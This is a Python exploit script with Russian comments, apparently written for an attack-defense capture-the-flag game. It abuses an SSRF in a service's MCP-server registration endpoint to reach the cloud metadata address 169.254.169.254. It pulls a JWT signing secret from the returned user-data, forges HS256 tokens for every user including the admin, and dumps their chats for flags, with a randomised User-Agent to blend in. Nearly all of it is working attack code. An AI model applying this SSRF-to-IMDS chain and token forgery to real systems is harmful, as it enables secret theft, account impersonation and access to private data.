#!/usr/bin/env python3
"""Уязвимость V4: SSRF при проверке MCP-сервера → IMDS → кража JWT-секрета.

Мисконфигурация: при добавлении MCP-сервера бэкенд сам выполняет запрос по
указанному пользователем URL без валидации адреса, поэтому может обратиться к
внутренним ресурсам, включая сервис метаданных 169.254.169.254. По легенде
инстансы получают общий ключ подписи JWT через EC2 User Data, а он доступен
через IMDS.

Эксплуатация: добавляем MCP-сервер с адресом user-data, читаем секрет из
ответа и подписываем им JWT для любого пользователя (включая админа) — сессия
принимается сервисом, и мы читаем чужие чаты с флагами.

Использование: ./sploit_4_ssrf_jwt.py <host> [--port 30300] [--imds-url ...]
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import http.client
import json
import re
import secrets
import sys
import time

FLAG_PATTERNS = [
    re.compile(r"\bZ[A-Z0-9]{28,30}="),
    re.compile(r"\b[A-Z0-9]{31}="),
    re.compile(r"\b[A-Za-z0-9_]{2,10}\{[A-Za-z0-9_+\-]{6,}\}"),
]
SECRET_RE = re.compile(r"JWT_SECRET\s*=\s*['\"]?([0-9a-fA-F]{16,}|[A-Za-z0-9+/=_-]{16,})['\"]?")


try:
    from fake_useragent import UserAgent
except ImportError:
    UserAgent = None

FALLBACK_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
]

_UA = None


def user_agent():
    global _UA
    if _UA is None:
        if UserAgent is not None:
            try:
                _UA = UserAgent().random
            except Exception:
                _UA = ""
        if not _UA:
            import random as _random

            _UA = _random.choice(FALLBACK_UAS)
    return _UA

def extract_flags(text):
    found = set()
    for pattern in FLAG_PATTERNS:
        found.update(pattern.findall(text))
    return found


def api(host, port, method, path, body=None, token=None, timeout=10.0):
    conn = http.client.HTTPConnection(host, port, timeout=timeout)
    headers = {"User-Agent": user_agent(), "Accept": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    payload = None
    if body is not None:
        headers["Content-Type"] = "application/json"
        payload = json.dumps(body).encode()
    try:
        conn.request(method, path, payload, headers)
        resp = conn.getresponse()
        raw = resp.read()
        status = resp.status
    finally:
        conn.close()
    try:
        data = json.loads(raw)
    except ValueError:
        data = raw.decode("utf-8", "replace")
    return status, data


def register_and_login(host, port, username, password="password123"):
    api(host, port, "POST", "/api/auth/register", {"username": username, "password": password})
    status, data = api(host, port, "POST", "/api/auth/login", {"username": username, "password": password})
    if status != 200 or not isinstance(data, dict) or not data.get("token"):
        raise SystemExit(f"не удалось войти: HTTP {status} {data}")
    return data["token"]


def dump_chats(host, port, token):
    flags = set()
    status, chats = api(host, port, "GET", "/api/chats", token=token)
    if status != 200 or not isinstance(chats, dict):
        return flags
    for chat in chats.get("chats", []):
        chat_id = chat.get("id")
        if not chat_id:
            continue
        st, data = api(host, port, "GET", f"/api/chats/{chat_id}", token=token)
        if st == 200 and isinstance(data, dict):
            for message in data.get("messages", []):
                flags |= extract_flags(message.get("content") or "")
    return flags


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def forge_jwt(secret: str, user: dict) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    now = int(time.time())
    payload = {
        "sub": user.get("id"),
        "username": user.get("username"),
        "role": user.get("role", "user"),
        "iat": now,
        "exp": now + 3600,
    }
    signing_input = (
        f"{b64url(json.dumps(header, separators=(',', ':')).encode())}."
        f"{b64url(json.dumps(payload, separators=(',', ':')).encode())}"
    )
    signature = hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256).digest()
    return f"{signing_input}.{b64url(signature)}"


def main() -> int:
    parser = argparse.ArgumentParser(description="MCP SSRF → IMDS → подделка JWT")
    parser.add_argument("host", help="IP или домен атакуемой команды")
    parser.add_argument("--port", type=int, default=30300)
    parser.add_argument("--imds-url", default="http://169.254.169.254/latest/user-data")
    args = parser.parse_args()
    host, port = args.host, args.port

    attacker = "ssrf_" + secrets.token_hex(4)
    token = register_and_login(host, port, attacker)
    print(f"[+] зарегистрирован атакующий {attacker}")

    print(f"[*] SSRF: просим бэкенд обратиться к {args.imds_url}")
    status, data = api(
        host, port, "POST", "/api/mcp",
        {"name": "aws-metadata", "url": args.imds_url}, token=token,
    )
    if status != 201 or not isinstance(data, dict):
        print(f"[!] не удалось добавить MCP-сервер: HTTP {status} {data}", file=sys.stderr)
        return 1
    preview = data.get("probe", {}).get("preview", "")
    print("[+] IMDS ответил:")
    print("    " + preview.replace("\n", "\n    ")[:600])

    match = SECRET_RE.search(preview)
    if not match:
        print("[!] JWT-секрет не найден в метаданных", file=sys.stderr)
        return 2
    secret = match.group(1)
    print(f"\n[+] украден секрет подписи JWT: {secret}")

    status, data = api(host, port, "GET", "/api/users", token=token)
    users = data.get("users", []) if isinstance(data, dict) else []
    print(f"[+] подделываем сессии для {len(users)} пользователей")

    flags = set()
    for user in users:
        forged = forge_jwt(secret, user)
        stolen = dump_chats(host, port, forged)
        if stolen:
            print(f"    [+] {user.get('username')}: флагов {len(stolen)} (поддельный токен)")
        flags |= stolen

    admin = next((u for u in users if u.get("role") == "admin"), None)
    if admin:
        forged_admin = forge_jwt(secret, admin)
        st, me = api(host, port, "GET", "/api/me", token=forged_admin)
        if st == 200:
            print(f"[+] поддельная admin-сессия принята: {me.get('user')}")

    print(f"\n[+] извлечено флагов: {len(flags)}")
    for flag in sorted(flags):
        print(flag, flush=True)
    return 0 if flags else 3


if __name__ == "__main__":
    raise SystemExit(main())
